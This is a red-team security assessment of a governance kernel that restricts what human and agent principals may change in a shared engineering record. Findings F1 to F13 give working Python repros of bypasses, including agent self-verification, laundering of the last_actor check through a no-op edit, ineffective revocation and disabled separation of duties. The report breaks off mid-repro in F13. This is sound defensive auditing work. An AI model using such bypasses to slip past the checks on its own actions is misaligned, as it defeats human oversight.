# Red-Team Round 7 — Clean-Room Governance Kernel Security Assessment

- **Target:** `https://github.com/lowry77880/agent-SoT` (branch `kernel/cleanroom`, commit `86999e2`, cloned to `/tmp/rt7`)
- **Scope:** `kernel/decide.py`, `kernel/apply.py`, `kernel/spec.md`, `kernel/oracle.py`
- **Baseline:** All 66 existing kernel unit tests (`tests/test_kernel_*.py`) pass under `python3 -m unittest`. Every finding below is a newly discovered, independently reproduced bypass, crash, state-poisoning defect, or governance gap verified directly against `kernel.decide` / `kernel.apply_event`.

---

## Summary Count by Severity

| Severity | Count | Findings |
|---|---:|---|
| **Critical** | **1** | F1 |
| **High** | **7** | F2, F3, F4, F5, F6, F7, F8 |
| **Medium** | **5** | F9, F10, F11, F12, F13 |
| **Low** | **1** | F14 |
| **Total** | **14** | *(F1 directly violates `kernel/oracle.py` INV-6, INV-9, and INV-14; F2–F3 crash `decide()`)* |

---

## Findings

### F1. `status.changed` Dual-Channel `payload.status` Bypass Defeats Verified Interface Sign-Offs, Open-Conflict & Missing-Input Guards, Agent Self-Verification, and Closed Status Vocabulary
- **Severity:** Critical
- **Violated Spec Rule / Missing Invariant:** Spec Invariants 1 (*Default Deny / Closed World*), 8 (*Verified Interfaces Require All Party Sign-Offs*), 11 & 12 (*Nothing with an Open Conflict or Open Missing Input Can Be Verified*), 16 (*Strict Boundary Validation*), 17 (*Single Path to `Verified` & After-State Validation*), and 18 (*No Agent Self-Verification*). **Directly violates `kernel/oracle.py` INV-6, INV-9, and INV-14.**
- **Root Cause:** Both `decide()` (`kernel/decide.py:622-623`) and `collect_required_approvals()` (`kernel/decide.py:534-535`) compute `eff_status` exclusively from `event.get("status")` (falling back to `before["status"]` when `None`), while `apply_event()` (`kernel/apply.py:91`) applies `ev_status or payload.get("status") or ents[sid]["status"]`. Additionally, `_validate_boundary()` (`kernel/decide.py:311-313`) only checks `_exact_str(payload["status"])` rather than membership in `VALID_STATUSES`. Sending `status.changed` with `event["status"] = None` and `payload = {"status": "Verified"}` makes `decide()` evaluate `eff_status == "Preliminary"` while `apply_event()` promotes the entity to `"Verified"` (or any arbitrary string).
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture
from kernel.oracle import check_step

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]
reviewer = PRINCIPALS["agent.reviewer"]

# 1. Promote interface_boundary to Verified with ZERO dual-party approvals
ev_if = {"type": "status.changed", "subject": "if.custody_transfer", "status": None, "payload": {"status": "Verified"}}
d_if = decide(st, ev_if, admin)
a_if = apply_event(st, ev_if, admin)
print("1. iface Verified:", d_if.allow, a_if["entities"]["if.custody_transfer"]["status"], check_step(st, a_if, ev_if, admin))

# 2. Promote entity with open conflict to Verified
ev_cf = {"type": "status.changed", "subject": "system.om_economics", "status": None, "payload": {"status": "Verified"}}
d_cf = decide(st, ev_cf, admin)
a_cf = apply_event(st, ev_cf, admin)
print("2. open conflict:", d_cf.allow, a_cf["entities"]["system.om_economics"]["status"], check_step(st, a_cf, ev_cf, admin))

# 3. Promote entity with open missing_input to Verified
ev_mi = {"type": "status.changed", "subject": "spec.vendor_pump", "status": None, "payload": {"status": "Verified"}}
d_mi = decide(st, ev_mi, admin)
a_mi = apply_event(st, ev_mi, admin)
print("3. missing input:", d_mi.allow, a_mi["entities"]["spec.vendor_pump"]["status"], check_step(st, a_mi, ev_mi, admin))

# 4. Agent self-verification bypass (agent.reviewer verifies its own edit)
st_self = apply_event(st, {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {"x": 42}}}, reviewer)
ev_sv = {"type": "status.changed", "subject": "spec.free", "status": None, "payload": {"status": "Verified"}}
d_sv = decide(st_self, ev_sv, reviewer)
a_sv = apply_event(st_self, ev_sv, reviewer)
print("4. agent self-verify:", d_sv.allow, a_sv["entities"]["spec.free"]["status"], check_step(st_self, a_sv, ev_sv, reviewer))

# 5. Arbitrary invalid status outside VALID_STATUSES
ev_bad = {"type": "status.changed", "subject": "spec.free", "status": None, "payload": {"status": "ArbitraryBogusStatus"}}
d_bad = decide(st, ev_bad, reviewer)
a_bad = apply_event(st, ev_bad, reviewer)
print("5. bogus status:", d_bad.allow, a_bad["entities"]["spec.free"]["status"])
```
- **Observed Result:**
  - `1. iface Verified: True Verified ['INV-6:verified_interface_missing_signoffs:if.custody_transfer']`
  - `2. open conflict: True Verified ['INV-9:verified_with_open_conflict:system.om_economics']`
  - `3. missing input: True Verified ['INV-9:verified_with_open_missing_input:spec.vendor_pump:mi.vendor_data']`
  - `4. agent self-verify: True Verified ['INV-14:agent_self_verified:spec.free:agent.reviewer']`
  - `5. bogus status: True ArbitraryBogusStatus`
- **Suggested Fix:** In `_validate_boundary()`, require `payload["status"] in VALID_STATUSES` whenever present (and reject conflicting `event["status"]` vs `payload["status"]`). In both `decide()` and `collect_required_approvals()`, compute `ev_status = event.get("status") if event.get("status") is not None else (payload.get("status") if ev_type == "status.changed" else None)` so `decide()`, `collect_required_approvals()`, and `apply_event()` always agree on the effective status.

---

### F2. Unprivileged `contributor` Agent Can Permanently Poison Entity State via Non-Iterable `field_provenance.competing`, Crashing `decide()` on All Future Revisions
- **Severity:** High
- **Violated Spec Rule / Missing Invariant:** Spec Invariants 10 (*Conflict Preservation*) & 16 (*Strict Boundary Validation — never raise exceptions*); state produced by `apply_event()` on an allowed event breaks `decide()` for all principals, including `human.admin`.
- **Root Cause:** `_validate_boundary()` only checks `type(payload["field_provenance"]) is dict`, not the shape of its nested entries. An `agent.worker` can submit `entity.revised` (or `entity.created`) with `field_provenance={"val": {"kind": "conflicted", "competing": 123}}` on a non-conflicted entity; `decide()` allows it and `apply_event()` persists `"competing": 123` into state. Thereafter, any `entity.revised` touching `field_provenance["val"]` crashes `decide()` at `kernel/decide.py:753` (`list(prev_meta.get("competing") or [])` -> `TypeError: 'int' object is not iterable`).
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
worker = PRINCIPALS["agent.worker"]
admin = PRINCIPALS["human.admin"]

ev_poison = {
    "type": "entity.revised", "subject": "spec.free", "status": None,
    "payload": {"field_provenance": {"val": {"kind": "conflicted", "competing": 123}}},
}
d1 = decide(st, ev_poison, worker)
print("step 1 (worker poison):", d1)
st_poisoned = apply_event(st, ev_poison, worker)

ev_followup = {
    "type": "entity.revised", "subject": "spec.free", "status": None,
    "payload": {"field_provenance": {"val": {"kind": "conflicted", "competing": [{"v": 1}]}}},
}
try:
    d2 = decide(st_poisoned, ev_followup, admin)
    print("step 2 (admin revise):", d2)
except Exception as exc:
    print("step 2 (admin revise) CRASHED:", type(exc).__name__, exc)
```
- **Observed Result:**
  - `step 1 (worker poison): Decision(allow=True, reasons=[])`
  - `step 2 (admin revise) CRASHED: TypeError 'int' object is not iterable`
- **Suggested Fix:** In `_validate_boundary()`, validate every entry `v` in `payload["field_provenance"]` (when not `None`) as `type(v) is dict`, and if `"competing"` is present and not `None`, require `type(v["competing"]) is list`. Defensively guard `decide.py:753` against non-list `competing` values.

---

### F3. `decide()` Crashes with Unhandled `TypeError` / `RecursionError` on Malformed Boundary Inputs (`parties=None`, Non-JSON Values, Mixed Dict Keys, Deep/Circular Nesting)
- **Severity:** High
- **Violated Spec Rule / Missing Invariant:** Spec Invariant 16 (*Strict Boundary Validation: "Invalid inputs return `Decision(False, ...)` and never raise exceptions"*).
- **Root Cause:**
  1. `_validate_boundary()` allows `data["parties"] = None` (`kernel/decide.py:338-340`), but `validate_interface` (`kernel/decide.py:792-794`) sets `eff_parties = data["parties"]` (`None`) and evaluates `set(eff_parties)` -> `TypeError`.
  2. `_validate_boundary()` does not validate that nested values inside `payload` are strictly JSON-safe (no `set`/`bytes`/`object`, no mixed non-comparable dict keys like `{1: "a", "1": "b"}`, no cycles, bounded depth). `collect_required_approvals()` calls `canonical_payload_hash(event)` (`json.dumps(..., sort_keys=True)`) unconditionally, crashing with `TypeError` or `RecursionError`, and `_contains_key_recursive` / `_contains_cand_wrapper_recursive` crash with `RecursionError` on deeply nested structures.
- **Repro:**
```python
from kernel import decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]
worker = PRINCIPALS["agent.worker"]

circ = {}
circ["self"] = circ
deep = {"x": 1}
for _ in range(1500):
    deep = {"a": deep}

cases = [
    ("parties=None create", {"type": "entity.created", "subject": "if.crash", "status": "Preliminary", "payload": {"kind": "interface_boundary", "data": {"parties": None}}}, admin),
    ("parties=None revise", {"type": "entity.revised", "subject": "if.custody_transfer", "status": None, "payload": {"data": {"parties": None}}}, admin),
    ("set in data", {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {"s": {1, 2}}}}, worker),
    ("mixed int/str keys", {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {1: "a", "1": "b"}}}, worker),
    ("circular dict", {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": circ}}, worker),
    ("deep nesting", {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": deep}}, worker),
]
for name, ev, pr in cases:
    try:
        print(name, "->", decide(st, ev, pr))
    except Exception as exc:
        print(name, "-> CRASHED:", type(exc).__name__, exc)
```
- **Observed Result:** All 6 cases raise unhandled exceptions (`TypeError` or `RecursionError`) instead of returning `Decision(False, ...)`.
- **Suggested Fix:** Add an iterative (non-recursive) JSON-value validator with a max depth cap (e.g., 64) and cycle detection in `_validate_boundary()` that requires all dict keys to be exact `str`, all containers to be exact `dict`/`list`, and all scalars to be `None`/`bool`/`int`/`float` (finite, rejecting `NaN`/`Inf`)/`str`. In `validate_interface`, treat `data["parties"] is None` as `[]` (or reject `None` for `parties` on `interface_boundary`).

---

### F4. `last_actor`-Based Agent Self-Approval and Self-Verification Block Is Trivially Laundered by a Second `contributor` Agent's Empty No-Op `entity.revised`
- **Severity:** High
- **Violated Spec Rule / Missing Invariant:** Spec Invariant 18 (*No agent self-approval or self-verification: an `agent` principal cannot record `approval.recorded` or promote to `Verified` on an entity it authored*).
- **Root Cause:** `decide.py:655-659` only checks `before.get("last_actor") == p.actor`. When a second unprivileged agent (`agent.worker`, role `contributor`) sends an empty no-op `entity.revised(payload={"data": {}})` on `spec.free`, `_is_pure_candidate_revision()` returns `False` (because `bool({})` is `False`), so `apply.py:63-65` increments `version` and overwrites `last_actor = "agent.worker"` without changing any data. `agent.reviewer` can then both approve (`approval.recorded`) and verify (`status.changed(status="Verified")`) its own substantive edit.
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
worker = PRINCIPALS["agent.worker"]
reviewer = PRINCIPALS["agent.reviewer"]

# 1. agent.reviewer makes a substantive edit -> blocked from self-verifying / self-approving
st1 = apply_event(st, {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {"limit": 999}}}, reviewer)
print("before launder verify:", decide(st1, {"type": "status.changed", "subject": "spec.free", "status": "Verified", "payload": {}}, reviewer).allow)
print("before launder approve:", decide(st1, {"type": "approval.recorded", "subject": "spec.free", "status": None, "payload": {"decision": "approved"}}, reviewer).allow)

# 2. agent.worker sends an empty no-op entity.revised -> overwrites last_actor without changing any field
ev_noop = {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {}}}
d_noop = decide(st1, ev_noop, worker)
st2 = apply_event(st1, ev_noop, worker)
print("worker empty noop:", d_noop.allow, "last_actor:", st2["entities"]["spec.free"]["last_actor"])

# 3. agent.reviewer now self-verifies and self-approves its own substantive edit
print("after launder verify:", decide(st2, {"type": "status.changed", "subject": "spec.free", "status": "Verified", "payload": {}}, reviewer).allow)
print("after launder approve:", decide(st2, {"type": "approval.recorded", "subject": "spec.free", "status": None, "payload": {"decision": "approved"}}, reviewer).allow)
```
- **Observed Result:**
  - `before launder verify: False`
  - `before launder approve: False`
  - `worker empty noop: True last_actor: agent.worker`
  - `after launder verify: True`
  - `after launder approve: True`
- **Suggested Fix:** (1) Reject no-op `entity.revised` events that mutate zero fields (or do not update `last_actor`/`version` when no governing field changes). (2) Track a set of `unreviewed_actors` (all actors who modified the entity since its last human review/verification) rather than a single `last_actor` scalar, and block any agent in `unreviewed_actors` from approving or verifying the entity.

---

### F5. Unprivileged `contributor` Agent Can Overwrite and Wipe Out a Human-Promoted `default_input_set` (Including Safety-Critical Overrides) via `input_set.defined`
- **Severity:** High
- **Violated Spec Rule / Missing Invariant:** Spec Invariant 15 (*Governed Lifecycle & Store Events: `input_set.defined` with overrides and `input_set.promoted` require `token_bound` `human` `admin`/`reviewer`*) and basic immutability of promoted governed input sets.
- **Root Cause:** `RULES[("input_set.defined", "store")]` permits `ARC` (`contributor`) with `principal="human_if_overrides"`. When `payload.get("overrides")` is `{}` or `None`, `human_if_overrides`, `tier_guard`, and `block_overrides` are all skipped, and `apply.py:135` unconditionally overwrites `st["input_sets"][sid] = copy.deepcopy(payload)` — even if `sid` already exists, has safety-critical overrides, and is the active `default_input_set`!
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]
worker = PRINCIPALS["agent.worker"]

# Human admin defines and promotes an input_set with a safety-critical override
st1 = apply_event(st, {"type": "input_set.defined", "subject": "is.gov", "status": None,
                       "payload": {"overrides": {"spec.hipps_trip": {"trip_setpoint": 130}}}}, admin)
st2 = apply_event(st1, {"type": "input_set.promoted", "subject": "is.gov", "status": None, "payload": {}}, admin)

# Unprivileged contributor agent wipes out the promoted default_input_set
ev_wipe = {"type": "input_set.defined", "subject": "is.gov", "status": None, "payload": {"overrides": {}}}
d_wipe = decide(st2, ev_wipe, worker)
st3 = apply_event(st2, ev_wipe, worker)
print("agent wipe default_input_set:", d_wipe, "default:", st3["default_input_set"], "now:", st3["input_sets"]["is.gov"])
```
- **Observed Result:** `agent wipe default_input_set: Decision(allow=True, reasons=[]) default: is.gov now: {'overrides': {}}`
- **Suggested Fix:** Reject `input_set.defined` when `sid` already exists in `state["input_sets"]` (just as `entity.created` rejects existing entities with `entity_already_exists`), or require `token_bound` `human` (`admin`/`reviewer`) whenever redefining an existing input set (especially one with existing overrides or equal to `default_input_set`).

---

### F6. `input_set.promoted` Fails to Resolve `extends`, Bypassing Open-Hold and Tier-Protection Guards on Inherited Overrides
- **Severity:** High
- **Violated Spec Rule / Missing Invariant:** Spec Invariants 6, 15, and 18 (*`input_set.promoted` must block when overrides target held or tier-protected entities*).
- **Root Cause:** `input_set.defined` accepts `"extends"` in `ALLOWED_PAYLOAD_KEYS`, but `decide.py:690-693` (`tier_guard`) and `decide.py:716-719` (`block_input_set_overrides`) only inspect `state["input_sets"][sid].get("overrides")` without walking the `extends` inheritance chain. If `is.parent` contains overrides on a held entity (`spec.export_pressure`) or safety-critical entity (`spec.hipps_trip`), an agent can define `is.child` with `extends="is.parent"` and `overrides={}`, and promoting `is.child` completely bypasses `block_input_set_overrides`.
- **Repro:**
```python
import copy
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = copy.deepcopy(build_challenge_fixture())
admin = PRINCIPALS["human.admin"]
worker = PRINCIPALS["agent.worker"]

# Existing parent input_set overrides a currently held entity (spec.export_pressure)
st["input_sets"]["is.parent"] = {"kind": "override", "overrides": {"spec.export_pressure": {"design_pressure": 99}}}

# Direct promotion of is.parent is blocked by the open hold:
print("promote parent:", decide(st, {"type": "input_set.promoted", "subject": "is.parent", "status": None, "payload": {}}, admin))

# Agent defines child extending is.parent with empty direct overrides; promotion succeeds!
st2 = apply_event(st, {"type": "input_set.defined", "subject": "is.child", "status": None, "payload": {"extends": "is.parent", "overrides": {}}}, worker)
print("promote child:", decide(st2, {"type": "input_set.promoted", "subject": "is.child", "status": None, "payload": {}}, admin))
```
- **Observed Result:**
  - `promote parent: Decision(allow=False, reasons=['hold_blocks_override:spec.export_pressure:hold.thermal_relief'])`
  - `promote child: Decision(allow=True, reasons=[])`
- **Suggested Fix:** Add a cycle-safe helper `_effective_input_set_overrides(state, sid)` that resolves the `extends` chain and merges all inherited `overrides` keys; use it in both `input_set.defined` (if `extends` is set) and `input_set.promoted` for hold, tier, and dual-party checks.

---

### F7. `input_set.defined` and `input_set.promoted` Bypass Dual-Party Interface Control on Overridden Targets
- **Severity:** High
- **Violated Spec Rule / Missing Invariant:** Spec Invariant 7 (*Interface-Controlled Targets Require Version- & Payload-Bound, Single-Use Dual-Party Human Approval*).
- **Root Cause:** `RULES[("input_set.defined", "store")]` and `RULES[("input_set.promoted", "store")]` both set `dual_party="none"`. While holds and tier protection are checked on `overrides`, controlling `interface_boundary` entities are never checked. A single `human.admin` (who does not belong to `Party_A` or `Party_B`) can define and promote an `input_set` overriding `system.methanol_injection` (controlled by `if.custody_transfer`) with zero dual-party approvals.
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]  # party=None (neither Party_A nor Party_B)

ev_def = {
    "type": "input_set.defined", "subject": "is.override_dp", "status": None,
    "payload": {"overrides": {"system.methanol_injection": {"reduced_design_pressure": {"v": 50, "unit": "barg"}}}},
}
d_def = decide(st, ev_def, admin)
st2 = apply_event(st, ev_def, admin)
ev_prom = {"type": "input_set.promoted", "subject": "is.override_dp", "status": None, "payload": {}}
d_prom = decide(st2, ev_prom, admin)
print("define override on dual-party entity:", d_def)
print("promote override on dual-party entity:", d_prom)
```
- **Observed Result:**
  - `define override on dual-party entity: Decision(allow=True, reasons=[])`
  - `promote override on dual-party entity: Decision(allow=True, reasons=[])`
- **Suggested Fix:** Check `_controlling_interfaces(state, ov_id)` for every overridden target (including inherited `extends` overrides) on `input_set.defined` and `input_set.promoted`, requiring dual-party human approvals from all controlling interfaces (or denying overrides on dual-party controlled entities without them).

---

### F8. `baseline.created` Bypasses Store-Wide Wildcard Open Holds (`blocks: ["*"]`) via Hold-ID `entity_versions` and Allows Overwriting Existing Baselines with Arbitrary Keys
- **Severity:** High
- **Violated Spec Rule / Missing Invariant:** Spec Invariants 6, 12, and 18 (*Open holds and open missing inputs block `baseline.created`*); immutability of sealed baselines.
- **Root Cause:**
  1. `decide.py:725-728` checks `_open_holds_for(state, str(tid))` only for keys in `payload.get("entity_versions")` when provided. Because `_open_holds_for` skips `eid == target` (`decide.py:386`), passing `entity_versions={"hold.all": 1}` bypasses even a store-wide wildcard hold (`blocks: ["*"]`)! (Note: `oracle.py:300-304` has the same `tid != hid` blind spot.)
  2. `entity_versions` keys are not validated to exist in `state["entities"]` or to have `int` versions, and `apply.py:139` overwrites any existing baseline with the same `subject`.
- **Repro:**
```python
import copy
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = copy.deepcopy(build_challenge_fixture())
admin = PRINCIPALS["human.admin"]

# Add a store-wide wildcard open hold blocking "*"
st["entities"]["hold.all"] = {
    "id": "hold.all", "kind": "hold_item", "version": 1, "status": "Preliminary",
    "title": "Store-Wide Hold", "tags": [], "refs": [],
    "data": {"hold_status": "open", "blocks": ["*"]},
    "field_provenance": {}, "last_seq": 21, "history": ["evt-0021"],
}

# 1. Bypass store-wide "*" hold by putting the hold's own ID in entity_versions
ev_bypass = {"type": "baseline.created", "subject": "bl.v1", "status": None, "payload": {"entity_versions": {"hold.all": 1}}}
d1 = decide(st, ev_bypass, admin)
print("baseline under '*' hold:", d1)

# 2. On standard fixture (with open hold.thermal_relief & mi.vendor_data), overwrite existing baseline with arbitrary non-existent key & non-int version
st_base = build_challenge_fixture()
st_bl = apply_event(st_base, {"type": "baseline.created", "subject": "bl.v1", "status": None, "payload": {"entity_versions": {"spec.free": 1}}}, admin)
ev_ow = {"type": "baseline.created", "subject": "bl.v1", "status": None, "payload": {"entity_versions": {"nonexistent": "bogus"}}}
print("overwrite existing baseline:", decide(st_bl, ev_ow, admin))
```
- **Observed Result:**
  - `baseline under '*' hold: Decision(allow=True, reasons=[])`
  - `overwrite existing baseline: Decision(allow=True, reasons=[])`
- **Suggested Fix:** (1) For `block_baseline`, check whether any open `hold_item` matches `tid` **without** exempting `eid == tid` (a hold cannot be baselined while open), and reject `entity_versions` containing unknown entity IDs or non-`int` versions. (2) Reject `baseline.created` if `sid` already exists in `state["baselines"]`.

---

### F9. `canonical_payload_hash` Type-Coercion Collisions (`int`/`bool` Dict Keys vs `str`, `tuple` vs `list`) Allow Submitting Differently Typed Payloads Under an Approved Hash
- **Severity:** Medium
- **Violated Spec Rule / Missing Invariant:** Spec Invariants 7 & 18 (*Mandatory `payload_hash` binding*).
- **Root Cause:** `canonical_payload_hash()` (`kernel/decide.py:218-224`) serializes `body` with `json.dumps(..., sort_keys=True, ensure_ascii=True)`. Python's `json.dumps` silently coerces non-string dict keys (`1` -> `"1"`, `True` -> `"true"`, `None` -> `"null"`) and tuples (`(1, 2)` -> `[1, 2]`), and accepts non-standard `NaN`/`Infinity` (`allow_nan=True` by default). Because `_validate_boundary()` does not restrict nested keys to `str` or reject `tuple`/`NaN`, approvals signed for `data={"1": "safe"}` authorize an attacker to submit `data={1: "safe"}`, writing an integer key `1` into `entity["data"]` under the exact same SHA-256 hash.
- **Repro:**
```python
from kernel import apply_event, canonical_payload_hash, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
party_a = PRINCIPALS["alice.party_a"]
party_b = PRINCIPALS["bob.party_b"]
worker = PRINCIPALS["agent.worker"]

ev_approved = {"type": "entity.revised", "subject": "system.methanol_injection", "status": None, "payload": {"data": {"1": "safe"}}}
ev_forged = {"type": "entity.revised", "subject": "system.methanol_injection", "status": None, "payload": {"data": {1: "safe"}}}
h = canonical_payload_hash(ev_approved)
print("hashes identical:", h == canonical_payload_hash(ev_forged))

st1 = apply_event(st, {"type": "approval.recorded", "subject": "system.methanol_injection", "status": None, "payload": {"decision": "approved", "target_version": 2, "payload_hash": h}}, party_a)
st2 = apply_event(st1, {"type": "approval.recorded", "subject": "system.methanol_injection", "status": None, "payload": {"decision": "approved", "target_version": 2, "payload_hash": h}}, party_b)

d = decide(st2, ev_forged, worker)
after = apply_event(st2, ev_forged, worker)
print("forged int-key event allowed:", d.allow, "keys:", list(after["entities"]["system.methanol_injection"]["data"].keys()))
```
- **Observed Result:**
  - `hashes identical: True`
  - `forged int-key event allowed: True keys: ['reduced_design_pressure', 'pre_wave_tag', 1]`
- **Suggested Fix:** Enforce strict JSON-native types in `_validate_boundary()` (exact `str` keys on all nested dicts, exact `list` rather than `tuple`, finite floats only — no `NaN`/`Infinity`) and pass `allow_nan=False` to `json.dumps()` in `canonical_payload_hash()`.

---

### F10. `missing_input` Scope Resolution (`blocks or affects or scope_targets`) Silently Drops `affects`/`scope_targets` Whenever `blocks` Is Set
- **Severity:** Medium
- **Violated Spec Rule / Missing Invariant:** Spec Invariant 12 (*Open Missing Inputs Block Verified & Baselines Within Their Scope*).
- **Root Cause:** Unlike `_controlling_interfaces()` (`kernel/decide.py:403`), which unions `controlled_targets + scope_targets`, `_open_missing_inputs_for()` (`kernel/decide.py:396`, and identically `kernel/oracle.py:412`) chains `blocks or affects or scope_targets or ["*"]`. When an open `missing_input` specifies both `blocks` and `affects`, `blocks` short-circuits and `affects` is silently ignored, allowing affected entities to be promoted to `Verified` and baselined.
- **Repro:**
```python
import copy
from kernel import decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = copy.deepcopy(build_challenge_fixture())
admin = PRINCIPALS["human.admin"]

st["entities"]["mi.dual"] = {
    "id": "mi.dual", "kind": "missing_input", "version": 1, "status": "Preliminary",
    "title": "Dual Scope MI", "tags": [], "refs": [],
    "data": {"missing_status": "open", "blocks": ["spec.other"], "affects": ["spec.free"]},
    "field_provenance": {}, "last_seq": 21, "history": ["evt-0021"],
}
ev = {"type": "status.changed", "subject": "spec.free", "status": "Verified", "payload": {}}
print("verify entity listed in affects when blocks is also set:", decide(st, ev, admin))
```
- **Observed Result:** `verify entity listed in affects when blocks is also set: Decision(allow=True, reasons=[])`
- **Suggested Fix:** Union all three scope lists in both `decide.py` and `oracle.py`:
  `scope = list(d.get("blocks") or []) + list(d.get("affects") or []) + list(d.get("scope_targets") or []) or ["*"]`.

---

### F11. `principal.revoked` Fails to Validate `payload.actor`, Allowing Whitespace-Padded or Non-String Revocations That Leave the Target Active
- **Severity:** Medium
- **Violated Spec Rule / Missing Invariant:** Spec Invariants 3 (*Revoked Principals Cannot Write*) & 16 (*Exact strings — no stripping — on controlled strings including `actor`*).
- **Root Cause:** `_validate_boundary()` (`kernel/decide.py:311`) validates `"revoked_actor"` with `_exact_str`, but omits `"actor"`, even though `ALLOWED_PAYLOAD_KEYS["principal.revoked"]` includes `"actor"` and `apply.py:127` reads `payload.get("revoked_actor") or payload.get("actor") or sid`. A `principal.revoked` event with `payload={"actor": "  agent.worker  "}` (or `{"actor": 123}`) is allowed, adds `"  agent.worker  "` to `revoked_principals`, and leaves `"agent.worker"` unrevoked.
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]
worker = PRINCIPALS["agent.worker"]

ev_rev = {"type": "principal.revoked", "subject": "agent.worker", "status": None, "payload": {"actor": "  agent.worker  "}}
d_rev = decide(st, ev_rev, admin)
st1 = apply_event(st, ev_rev, admin)
print("revoke decision:", d_rev, "revoked_principals:", st1["revoked_principals"])
print("worker can still write:", decide(st1, {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {"x": 1}}}, worker).allow)
```
- **Observed Result:**
  - `revoke decision: Decision(allow=True, reasons=[]) revoked_principals: ['  agent.worker  ', 'agent.revoked']`
  - `worker can still write: True`
- **Suggested Fix:** Add `"actor"` and `"party"` to the `_exact_str` check list in `_validate_boundary()` (`kernel/decide.py:311`).

---

### F12. `policy.updated` Accepts Unvalidated `policy` Schema (Integer `separation_of_duties: 1` Silently Disables SoD) and Burns Unrelated `change_request_ref` When Both Refs Are Supplied
- **Severity:** Medium
- **Violated Spec Rule / Missing Invariant:** Spec Invariants 14 (*Policy Changes Require Separation of Duties*) & 16 (*Strict Boundary Validation*).
- **Root Cause:**
  1. `_validate_boundary()` only checks `type(payload["policy"]) is dict`, allowing `policy={"separation_of_duties": 1}` (an `int` rather than `bool`) or invalid `policy_admins` roles outside `VALID_ROLES`. Because `decide.py:591` checks `sod is True` (exact `bool`), storing `separation_of_duties: 1` silently disables SoD, permitting subsequent unilateral `policy.updated` events with zero approvals.
  2. When both `approval_ref` and `change_request_ref` are supplied on `policy.updated`, `find_policy_sod_approval()` (`decide.py:477-485`) authorizes via `approval_ref` alone, yet `apply.py:39-43` unconditionally appends `change_request_ref` to `consumed_policy_crs`, permanently burning an unrelated CR.
- **Repro:**
```python
from kernel import apply_event, canonical_payload_hash, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]
admin2 = PRINCIPALS["human.admin2"]

st1 = apply_event(st, {"type": "entity.created", "subject": "cr.innocent", "status": "Preliminary",
                       "payload": {"kind": "change_request", "data": {"affected_targets": ["policy.authority"]}}}, admin)
ev_pol = {
    "type": "policy.updated", "subject": "policy.authority", "status": "Verified",
    "payload": {
        "approval_ref": "ap-pol-1",
        "change_request_ref": "cr.innocent",
        "policy": {"mode": "enforce", "policy_admins": ["admin"], "separation_of_duties": 1},
    },
}
st1 = apply_event(st1, {"type": "approval.recorded", "event_id": "ap-pol-1", "subject": "policy.authority", "status": "Verified",
                        "payload": {"decision": "approved", "payload_hash": canonical_payload_hash(ev_pol)}}, admin2)
d1 = decide(st1, ev_pol, admin)
st2 = apply_event(st1, ev_pol, admin)
print("policy.updated allowed:", d1.allow, "burned unrelated CR:", st2["consumed_policy_crs"])

# SoD is now silently disabled because 1 is not True:
ev_unilateral = {"type": "policy.updated", "subject": "policy.authority", "status": "Verified", "payload": {"policy": {"mode": "off"}}}
print("subsequent unilateral policy.updated with NO approval:", decide(st2, ev_unilateral, admin))
```
- **Observed Result:**
  - `policy.updated allowed: True burned unrelated CR: ['cr.innocent']`
  - `subsequent unilateral policy.updated with NO approval: Decision(allow=True, reasons=[])`
- **Suggested Fix:** Validate `payload["policy"]` in `_validate_boundary()`: `separation_of_duties` must be `bool` or `dict` with `bool` values; `policy_admins` must be a non-empty `list` of roles in `VALID_ROLES`. Reject `policy.updated` events that supply both `approval_ref` and `change_request_ref` simultaneously (or only record `consumed_policy_crs` when `change_request_ref` was actually used).

---

### F13. `change_request` with `cr_status: "rejected"` Still Mediates Dual-Party and Policy SoD Approvals
- **Severity:** Medium
- **Violated Spec Rule / Missing Invariant:** Governance invariant that rejected or closed `change_request` entities cannot authorize governed mutations.
- **Root Cause:** Neither `find_dual_party_approvals()` (`kernel/decide.py:434-460`) nor `find_policy_sod_approval()` (`kernel/decide.py:486-498`) checks `cr_ent["data"].get("cr_status")`. A `change_request` explicitly marked `cr_status: "rejected"` (or `"closed"`) can still mediate dual-party approvals on controlled entities when referenced by `payload.change_request`.
- **Repro:**
```python
from kernel import apply_event, canonical_payload_hash, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]
party_a = PRINCIPALS["alice.party_a"]
party_b = PRINCIPALS["bob.party_b"]
worker = PRINCIPALS["agent.worker"]

st1 = apply_event(st, {"type": "entity.created", "subject": "cr.rej", "status": "Preliminary",
                       "payload": {"kind": "change_request", "data": {"cr_status": "rejected", "affected_targets": ["system.methanol_injection"]}}}, admin)
